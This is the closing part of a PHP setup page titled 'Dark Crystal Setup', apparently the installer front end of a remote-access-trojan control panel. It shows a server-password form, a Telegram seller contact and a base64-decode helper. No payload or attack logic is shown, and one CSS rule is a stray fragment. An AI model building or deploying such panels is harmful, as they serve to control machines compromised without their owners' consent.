.ring i{position:absolute;inset:0;border-radius:50%;border:2px solid transparent;
  border-top-color:var(--silver-2);border-right-color:rgba(255,255,255,.25);
  animation:spin .9s linear infinite}
.ring i:nth-child(2){inset:6px;border-top-color:rgba(255,255,255,.25);border-right-color:var(--silver-2);
  animation-direction:reverse;animation-duration:.7s}
@keyframes spin{to{transform:rotate(360deg)}}
.overlay p{font-size:.84rem;color:var(--muted)}

.done{display:none;text-align:left}
.done.on{display:block;animation:cardIn .35s cubic-bezier(.22,.61,.36,1) both}
to{transform:scale(1);opacity:1}}
.done h2{font-size:1rem;font-weight:650;margin-bottom:6px}
.done p{color:var(--muted);font-size:.85rem;line-height:1.6}
.addr{margin:12px 0 0;padding:11px 12px;border-radius:8px;background:rgba(20,21,24,.5);
  border:1px solid rgba(255,255,255,.12);
  font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
  font-size:.8rem;color:var(--text);word-break:break-all;user-select:all}
.note{margin-top:8px;font-size:.74rem;color:var(--muted)}
@media (max-width:420px){.card{padding:24px 20px 22px}}
</style>
</head>
<body>

<main class="card">
<?php if ($dc_page === 'form'): ?>
  <h1>Dark Crystal Setup</h1>
  <form method="post" action="install.php" id="dcform">
    <label for="serverpass">Server password</label>
    <div class="field">
      <input id="serverpass" name="serverpass" type="password" placeholder="&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;" autocomplete="off" required autofocus>
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#71767c" stroke-width="1.8"
           stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
        <rect x="4" y="10.5" width="16" height="10" rx="2.5"/>
        <path d="M8 10.5V8a4 4 0 0 1 8 0v2.5"/>
      </svg>
    </div>
    <button class="btn" name="instserv" type="submit">Install</button>
  </form>

  <div class="foot">
    <a href="https://t.me/binu1337" target="_blank" rel="noopener noreferrer">
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" aria-hidden="true">
        <circle cx="12" cy="12" r="10" stroke="#71767c" stroke-width="1.6"/>
        <path d="M20.4 4.6 3.1 11.2c-.7.3-.7 1.2 0 1.4l3.6 1.1 1.4 4.4c.2.5.8.6 1.2.2l2-2 3.6 2.6c.5.4 1.1 0 1.2-.5l3-13.2c.1-.6-.5-1-1-.6z"
              fill="#71767c"/>
      </svg>
      <span>Telegram&nbsp;&nbsp;@binu1337</span>
    </a>
  </div>
<?php else: ?>
  <?php echo $dc_result; ?>
<?php endif; ?>
</main>

<div class="overlay" id="ov">
  <div class="box">
    <div class="ring"><i></i><i></i></div>
    <p>Installing&#8230;</p>
  </div>
</div>

<script>
document.getElementById('dcform') && document.getElementById('dcform').addEventListener('submit', function(){
  document.getElementById('ov').classList.add('on');
});
</script>
</body>
</html>
<?php
function dc_b64($s) { return base64_decode($s); }
?>
